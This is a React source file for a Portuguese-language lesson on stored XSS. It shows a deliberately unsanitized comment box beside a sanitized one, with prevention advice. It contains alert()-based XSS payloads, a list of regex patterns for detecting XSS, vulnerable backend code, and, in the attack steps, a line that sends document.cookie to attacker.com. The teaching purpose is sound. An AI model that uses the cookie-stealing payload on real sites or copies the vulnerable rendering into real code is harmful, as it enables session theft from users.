import { useState } from "react";
import { ActivityTemplate } from "@/components/ActivityTemplate";
import { DemoBox } from "@/components/DemoBox";
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Textarea } from "@/components/ui/textarea";
import { Alert, AlertDescription } from "@/components/ui/alert";
import { Badge } from "@/components/ui/badge";
import { Tabs, TabsContent, TabsList, TabsTrigger } from "@/components/ui/tabs";
import { Avatar, AvatarFallback } from "@/components/ui/avatar";
import { MessageSquare, AlertTriangle, CheckCircle2, Shield, Trash2, User, Clock } from "lucide-react";

interface Comment {
  id: number;
  author: string;
  content: string;
  timestamp: string;
  isXSS?: boolean;
}

const StoredXSS = () => {
  const [vulnerableComments, setVulnerableComments] = useState<Comment[]>([
    { id: 1, author: "João Silva", content: "Ótimo artigo! Muito informativo.", timestamp: "2 horas atrás" },
    { id: 2, author: "Maria Santos", content: "Adorei o conteúdo, parabéns!", timestamp: "1 hora atrás" }
  ]);
  
  const [secureComments, setSecureComments] = useState<Comment[]>([
    { id: 1, author: "João Silva", content: "Ótimo artigo! Muito informativo.", timestamp: "2 horas atrás" },
    { id: 2, author: "Maria Santos", content: "Adorei o conteúdo, parabéns!", timestamp: "1 hora atrás" }
  ]);

  const [currentUser, setCurrentUser] = useState("Visitante");
  const [newComment, setNewComment] = useState("");
  const [attackDetected, setAttackDetected] = useState(false);

  // Detectar padrões XSS
  const detectXSS = (input: string): boolean => {
    const xssPatterns = [
      /<script/i,
      /javascript:/i,
      /onerror=/i,
      /onload=/i,
      /<img/i,
      /<svg/i,
      /<iframe/i,
      /onclick=/i,
      /onmouseover=/i
    ];
    return xssPatterns.some(pattern => pattern.test(input));
  };

  // Sanitizar HTML (escape)
  const sanitizeHTML = (input: string): string => {
    return input
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#x27;')
      .replace(/\//g, '&#x2F;');
  };

  // Adicionar comentário vulnerável (SEM sanitização)
  const addVulnerableComment = () => {
    if (!newComment.trim()) return;

    const isXSS = detectXSS(newComment);
    
    const comment: Comment = {
      id: vulnerableComments.length + 1,
      author: currentUser,
      content: newComment, // VULNERÁVEL: Armazena HTML direto!
      timestamp: "Agora",
      isXSS
    };

    setVulnerableComments([...vulnerableComments, comment]);
    setAttackDetected(isXSS);
    setNewComment("");
  };

  // Adicionar comentário seguro (COM sanitização)
  const addSecureComment = () => {
    if (!newComment.trim()) return;

    const isXSS = detectXSS(newComment);
    
    const comment: Comment = {
      id: secureComments.length + 1,
      author: currentUser,
      content: sanitizeHTML(newComment), // SEGURO: Sanitiza antes de armazenar!
      timestamp: "Agora",
      isXSS
    };

    setSecureComments([...secureComments, comment]);
    
    if (isXSS) {
      setAttackDetected(true);
    }
    
    setNewComment("");
  };

  const clearVulnerableComments = () => {
    setVulnerableComments([
      { id: 1, author: "João Silva", content: "Ótimo artigo! Muito informativo.", timestamp: "2 horas atrás" },
      { id: 2, author: "Maria Santos", content: "Adorei o conteúdo, parabéns!", timestamp: "1 hora atrás" }
    ]);
    setAttackDetected(false);
  };

  const clearSecureComments = () => {
    setSecureComments([
      { id: 1, author: "João Silva", content: "Ótimo artigo! Muito informativo.", timestamp: "2 horas atrás" },
      { id: 2, author: "Maria Santos", content: "Adorei o conteúdo, parabéns!", timestamp: "1 hora atrás" }
    ]);
    setAttackDetected(false);
  };

  const examplePayloads = [
    { 
      payload: "<script>alert('XSS Armazenado!')</script>", 
      description: "Script persistente - afeta todos os usuários" 
    },
    { 
      payload: "<img src=x onerror=alert('Todos veem isso!')>", 
      description: "Evento onerror - executa para cada visitante" 
    },
    { 
      payload: "<svg onload=alert('XSS Permanente')>", 
      description: "SVG malicioso armazenado no banco" 
    },
    { 
      payload: "<iframe src='javascript:alert(\"Stored XSS\")'></iframe>", 
      description: "Iframe persistente com código malicioso" 
    }
  ];

  const demoComponent = (
    <DemoBox 
      title="Sistema de Comentários - Stored XSS"
      description="Simule comentários maliciosos que são armazenados e afetam todos os visitantes"
    >
      <div className="space-y-4">
        {/* Seletor de Usuário */}
        <Card className="bg-muted/50">
          <CardContent className="pt-4">
            <div className="flex items-center gap-3">
              <User className="h-5 w-5" />
              <div className="flex-1">
                <label className="text-sm font-medium">Simular como:</label>
                <div className="flex gap-2 mt-2">
                  <Button
                    onClick={() => setCurrentUser("Visitante")}
                    variant={currentUser === "Visitante" ? "default" : "outline"}
                    size="sm"
                  >
                    Visitante
                  </Button>
                  <Button
                    onClick={() => setCurrentUser("Atacante")}
                    variant={currentUser === "Atacante" ? "destructive" : "outline"}
                    size="sm"
                  >
                    Atacante
                  </Button>
                  <Button
                    onClick={() => setCurrentUser("Maria")}
                    variant={currentUser === "Maria" ? "default" : "outline"}
                    size="sm"
                  >
                    Maria
                  </Button>
                </div>
              </div>
              <Badge>{currentUser}</Badge>
            </div>
          </CardContent>
        </Card>

        <Tabs defaultValue="vulnerable" className="w-full">
          <TabsList className="grid w-full grid-cols-2">
            <TabsTrigger value="vulnerable">🔴 Comentários Vulneráveis</TabsTrigger>
            <TabsTrigger value="secure">🛡️ Comentários Seguros</TabsTrigger>
          </TabsList>

          <TabsContent value="vulnerable" className="space-y-4">
            <Card className="bg-destructive/10 border-destructive/50">
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <MessageSquare className="h-5 w-5 text-destructive" />
                  Seção de Comentários (SEM Sanitização)
                </CardTitle>
                <CardDescription>
                  Comentários são armazenados e exibidos sem filtrar HTML/JavaScript
                </CardDescription>
              </CardHeader>
              <CardContent className="space-y-4">
                <Alert variant="destructive">
                  <AlertTriangle className="h-4 w-4" />
                  <AlertDescription>
                    <strong>Vulnerável!</strong> Comentários são salvos no "banco de dados" sem sanitização. 
                    Scripts maliciosos serão executados para TODOS os visitantes!
                  </AlertDescription>
                </Alert>

                {/* Lista de Comentários Vulneráveis */}
                <div className="space-y-3">
                  <div className="flex items-center justify-between">
                    <h4 className="text-sm font-semibold">{vulnerableComments.length} Comentários:</h4>
                    <Button
                      onClick={clearVulnerableComments}
                      variant="ghost"
                      size="sm"
                    >
                      <Trash2 className="h-4 w-4 mr-1" />
                      Limpar
                    </Button>
                  </div>

                  {vulnerableComments.map((comment) => (
                    <div 
                      key={comment.id} 
                      className={`p-4 rounded-lg border ${
                        comment.isXSS 
                          ? 'bg-destructive/20 border-destructive' 
                          : 'bg-card border-border'
                      }`}
                    >
                      <div className="flex items-start gap-3">
                        <Avatar className="h-10 w-10">
                          <AvatarFallback>{comment.author[0]}</AvatarFallback>
                        </Avatar>
                        <div className="flex-1">
                          <div className="flex items-center gap-2 mb-1">
                            <span className="font-semibold text-sm">{comment.author}</span>
                            {comment.isXSS && (
                              <Badge variant="destructive" className="text-xs">
                                ⚠️ XSS
                              </Badge>
                            )}
                            <span className="text-xs text-muted-foreground flex items-center gap-1">
                              <Clock className="h-3 w-3" />
                              {comment.timestamp}
                            </span>
                          </div>
                          {/* VULNERÁVEL: dangerouslySetInnerHTML */}
                          <div 
                            className="text-sm"
                            dangerouslySetInnerHTML={{ __html: comment.content }}
                          />
                        </div>
                      </div>
                    </div>
                  ))}
                </div>

                {attackDetected && (
                  <Alert variant="destructive">
                    <AlertTriangle className="h-4 w-4" />
                    <AlertDescription>
                      🚨 <strong>Stored XSS Detectado!</strong> Um payload malicioso foi armazenado no banco de dados. 
                      Agora TODOS os usuários que visitarem esta página serão afetados! Em um cenário real, isso poderia:
                      <ul className="list-disc list-inside mt-2 text-xs">
                        <li>Roubar cookies de sessão de todos os visitantes</li>
                        <li>Capturar credenciais digitadas</li>
                        <li>Redirecionar usuários para sites maliciosos</li>
                        <li>Desfigurar a página para todos</li>
                      </ul>
                    </AlertDescription>
                  </Alert>
                )}

                {/* Formulário de Comentário */}
                <div className="space-y-3 pt-4 border-t">
                  <h4 className="text-sm font-semibold">Adicionar Comentário:</h4>
                  <Textarea
                    placeholder="Escreva seu comentário... ou tente um payload XSS"
                    value={newComment}
                    onChange={(e) => setNewComment(e.target.value)}
                    rows={3}
                  />
                  <Button
                    onClick={addVulnerableComment}
                    variant="destructive"
                    className="w-full"
                  >
                    <MessageSquare className="mr-2 h-4 w-4" />
                    Postar Comentário (Vulnerável)
                  </Button>
                </div>

                <div className="bg-muted p-4 rounded-md">
                  <h4 className="font-semibold text-sm mb-2">Código Backend Vulnerável:</h4>
                  <pre className="text-xs bg-black text-green-400 p-3 rounded overflow-x-auto">
{`// ❌ VULNERÁVEL - Armazena HTML direto
app.post('/comments', (req, res) => {
  const comment = {
    author: req.body.author,
    content: req.body.content // Sem sanitização!
  };
  
  // Salva no banco COM código malicioso
  db.comments.insert(comment);
  res.json({ success: true });
});

// Retorna comentários SEM sanitizar
app.get('/comments', (req, res) => {
  const comments = db.comments.findAll();
  res.json(comments); // Script executará no frontend!
});`}
                  </pre>
                </div>
              </CardContent>
            </Card>
          </TabsContent>

          <TabsContent value="secure" className="space-y-4">
            <Card className="bg-green-50 dark:bg-green-950 border-green-500/50">
              <CardHeader>
                <CardTitle className="flex items-center gap-2">
                  <Shield className="h-5 w-5 text-green-600" />
                  Seção de Comentários (COM Sanitização)
                </CardTitle>
                <CardDescription>
                  Comentários são sanitizados antes de serem armazenados no banco
                </CardDescription>
              </CardHeader>
              <CardContent className="space-y-4">
                <Alert className="border-green-500 bg-green-100 dark:bg-green-900">
                  <CheckCircle2 className="h-4 w-4 text-green-600" />
                  <AlertDescription>
                    <strong>Protegido!</strong> Todos os comentários passam por sanitização antes de serem salvos. 
                    Tags HTML são convertidas em texto seguro.
                  </AlertDescription>
                </Alert>

                {/* Lista de Comentários Seguros */}
                <div className="space-y-3">
                  <div className="flex items-center justify-between">
                    <h4 className="text-sm font-semibold">{secureComments.length} Comentários:</h4>
                    <Button
                      onClick={clearSecureComments}
                      variant="ghost"
                      size="sm"
                    >
                      <Trash2 className="h-4 w-4 mr-1" />
                      Limpar
                    </Button>
                  </div>

                  {secureComments.map((comment) => (
                    <div 
                      key={comment.id} 
                      className="p-4 rounded-lg border bg-card border-border"
                    >
                      <div className="flex items-start gap-3">
                        <Avatar className="h-10 w-10">
                          <AvatarFallback>{comment.author[0]}</AvatarFallback>
                        </Avatar>
                        <div className="flex-1">
                          <div className="flex items-center gap-2 mb-1">
                            <span className="font-semibold text-sm">{comment.author}</span>
                            {comment.isXSS && (
                              <Badge className="text-xs bg-green-600">
                                ✅ Bloqueado
                              </Badge>
                            )}
                            <span className="text-xs text-muted-foreground flex items-center gap-1">
                              <Clock className="h-3 w-3" />
                              {comment.timestamp}
                            </span>
                          </div>
                          {/* SEGURO: Já sanitizado, pode usar dangerouslySetInnerHTML */}
                          <div 
                            className="text-sm"
                            dangerouslySetInnerHTML={{ __html: comment.content }}
                          />
                        </div>
                      </div>
                    </div>
                  ))}
                </div>

                {/* Formulário de Comentário */}
                <div className="space-y-3 pt-4 border-t">
                  <h4 className="text-sm font-semibold">Adicionar Comentário:</h4>
                  <Textarea
                    placeholder="Escreva seu comentário... (será sanitizado automaticamente)"
                    value={newComment}
                    onChange={(e) => setNewComment(e.target.value)}
                    rows={3}
                  />
                  <Button
                    onClick={addSecureComment}
                    className="w-full bg-green-600 hover:bg-green-700"
                  >
                    <Shield className="mr-2 h-4 w-4" />
                    Postar Comentário (Seguro)
                  </Button>
                </div>

                <div className="bg-muted p-4 rounded-md">
                  <h4 className="font-semibold text-sm mb-2">Código Backend Seguro:</h4>
                  <pre className="text-xs bg-black text-green-400 p-3 rounded overflow-x-auto">
{`// ✅ SEGURO - Sanitiza antes de armazenar
const DOMPurify = require('isomorphic-dompurify');

app.post('/comments', (req, res) => {
  const comment = {
    author: sanitize(req.body.author),
    content: DOMPurify.sanitize(req.body.content, {
      ALLOWED_TAGS: [], // Sem HTML permitido
      ALLOWED_ATTR: []
    })
  };
  
  // Salva no banco já sanitizado
  db.comments.insert(comment);
  res.json({ success: true });
});

// Alternativa: Escape HTML
const escapeHTML = (str) => {
  return str
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
};`}
                  </pre>
                </div>
              </CardContent>
            </Card>
          </TabsContent>
        </Tabs>

        {/* Payloads de Exemplo */}
        <Card className="bg-muted">
          <CardHeader>
            <CardTitle className="text-sm">Payloads Stored XSS para Testar</CardTitle>
          </CardHeader>
          <CardContent>
            <div className="space-y-2">
              <p className="text-xs text-muted-foreground mb-2">
                💡 Clique para testar um payload:
              </p>
              {examplePayloads.map((item, index) => (
                <button
                  key={index}
                  onClick={() => setNewComment(item.payload)}
                  className="w-full text-left p-2 rounded-md bg-background hover:bg-accent/50 transition-colors"
                >
                  <code className="text-xs font-mono block text-destructive break-all">
                    {item.payload}
                  </code>
                  <p className="text-xs text-muted-foreground mt-1">{item.description}</p>
                </button>
              ))}
            </div>
          </CardContent>
        </Card>

        {/* Comparação Visual */}
        <Card className="bg-card">
          <CardHeader>
            <CardTitle className="text-sm">Diferença: Reflected vs Stored XSS</CardTitle>
          </CardHeader>
          <CardContent className="space-y-3 text-sm">
            <div className="bg-amber-50 dark:bg-amber-950 p-3 rounded-md border border-amber-500/30">
              <p className="font-semibold mb-2">🔄 Reflected XSS:</p>
              <ul className="text-xs space-y-1 list-disc list-inside text-muted-foreground">
                <li>Payload enviado na URL ou formulário</li>
                <li>Executado imediatamente, apenas para quem clicou</li>
                <li>NÃO persiste no banco de dados</li>
                <li>Requer engenharia social (vítima clicar no link)</li>
              </ul>
            </div>

            <div className="bg-destructive/10 p-3 rounded-md border border-destructive/30">
              <p className="font-semibold mb-2">💾 Stored XSS (Mais Perigoso):</p>
              <ul className="text-xs space-y-1 list-disc list-inside text-muted-foreground">
                <li>Payload armazenado permanentemente no banco de dados</li>
                <li>Executa para TODOS os usuários que visitarem a página</li>
                <li>Persiste até ser removido do banco</li>
                <li>NÃO requer engenharia social - afeta automaticamente</li>
                <li>Impacto muito maior (pode afetar milhares de usuários)</li>
              </ul>
            </div>
          </CardContent>
        </Card>
      </div>
    </DemoBox>
  );

  return (
    <ActivityTemplate
      title="Stored XSS (Persistent XSS)"
      subtitle="Cross-Site Scripting Armazenado - A vulnerabilidade mais perigosa de XSS"
      difficulty="Difícil"
      explanation="Stored XSS (também chamado de Persistent XSS) é a forma mais perigosa de Cross-Site Scripting. Diferente do Reflected XSS, onde o payload existe apenas na requisição/resposta, o Stored XSS persiste no banco de dados da aplicação. Isso significa que o código malicioso é armazenado permanentemente e executado automaticamente para TODOS os usuários que visitarem a página comprometida, sem necessidade de engenharia social. É comum em sistemas de comentários, perfis de usuário, fóruns, chats e qualquer área onde usuários podem postar conteúdo que é exibido para outros. Um único ataque pode comprometer centenas ou milhares de usuários automaticamente, roubando cookies, capturando credenciais, ou realizando ações em nome de todos os visitantes."
      demoComponent={demoComponent}
      attackSteps={[
        {
          number: 1,
          title: "Identificar Campo de Entrada Persistente",
          description: "O atacante encontra um campo onde o conteúdo é salvo no banco de dados e exibido para outros usuários (comentários, bio de perfil, posts em fórum, mensagens de chat, etc)."
        },
        {
          number: 2,
          title: "Criar Payload XSS Malicioso",
          description: "O atacante elabora código JavaScript que rouba cookies, captura senhas ou realiza ações maliciosas. Exemplo: <script>fetch('http://attacker.com/?cookie='+document.cookie)</script>"
        },
        {
          number: 3,
          title: "Submeter Payload ao Sistema",
          description: "O atacante posta o comentário/conteúdo malicioso através do formulário da aplicação. Se não houver sanitização, o código é armazenado no banco de dados exatamente como enviado."
        },
        {
          number: 4,
          title: "Payload é Persistido no Banco",
          description: "O servidor salva o payload malicioso no banco de dados sem sanitizar. O script agora faz parte permanente dos dados da aplicação."
        },
        {
          number: 5,
          title: "Execução Automática para Todos os Visitantes",
          description: "Sempre que qualquer usuário carregar a página (visualizar comentários, ver perfil, etc), o navegador executa o script malicioso armazenado, comprometendo automaticamente todos os visitantes sem necessidade de clicarem em links suspeitos."
        }
      ]}
      preventionMeasures={[
        {
          title: "Sanitização no Backend Antes de Armazenar",
          description: "Use bibliotecas como DOMPurify, bleach (Python) ou HTMLPurifier para sanitizar TODO conteúdo ANTES de salvar no banco. Configure ALLOWED_TAGS e ALLOWED_ATTR de acordo com necessidade (geralmente vazio para máxima segurança)."
        },
        {
          title: "Escape HTML na Saída",
          description: "Mesmo com sanitização no input, sempre faça escape de caracteres HTML ao exibir conteúdo. Frameworks modernos (React, Vue, Angular) fazem isso automaticamente, mas evite usar dangerouslySetInnerHTML, v-html ou innerHTML sem sanitização."
        },
        {
          title: "Content Security Policy (CSP)",
          description: "Implemente headers CSP rigorosos para bloquear scripts inline. Exemplo: Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted-cdn.com; object-src 'none'. Isso impede execução de scripts mesmo se XSS passar pela sanitização."
        },
        {
          title: "Validação de Input com Whitelist",
          description: "Use whitelist de caracteres/tags permitidos ao invés de blacklist. Se só precisa de texto simples, bloqueie TODOS os caracteres HTML (<, >, &, etc). Se precisa de formatação, permita apenas tags seguras (b, i, strong, em)."
        },
        {
          title: "HttpOnly e Secure Cookies",
          description: "Configure cookies de sessão com flags HttpOnly (JavaScript não pode acessar) e Secure (apenas HTTPS). Isso mitiga roubo de cookies via XSS: Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Strict"
        },
        {
          title: "Validação no Cliente E Servidor",
          description: "Implemente validação client-side para UX, mas SEMPRE valide no backend. Atacantes podem contornar JavaScript frontend facilmente usando Burp Suite ou requisições diretas à API."
        },
        {
          title: "Contextual Encoding",
          description: "Use encoding apropriado para o contexto: HTML entity encoding para HTML, JavaScript encoding para JS, URL encoding para URLs. Não use mesma sanitização para todos os contextos."
        },
        {
          title: "Regular Security Audits",
          description: "Faça auditorias regulares no banco de dados procurando por scripts já armazenados. Use ferramentas automatizadas (OWASP ZAP, Burp Suite) e testes manuais em ambientes de staging antes de produção."
        }
      ]}
    />
  );
};

export default StoredXSS;
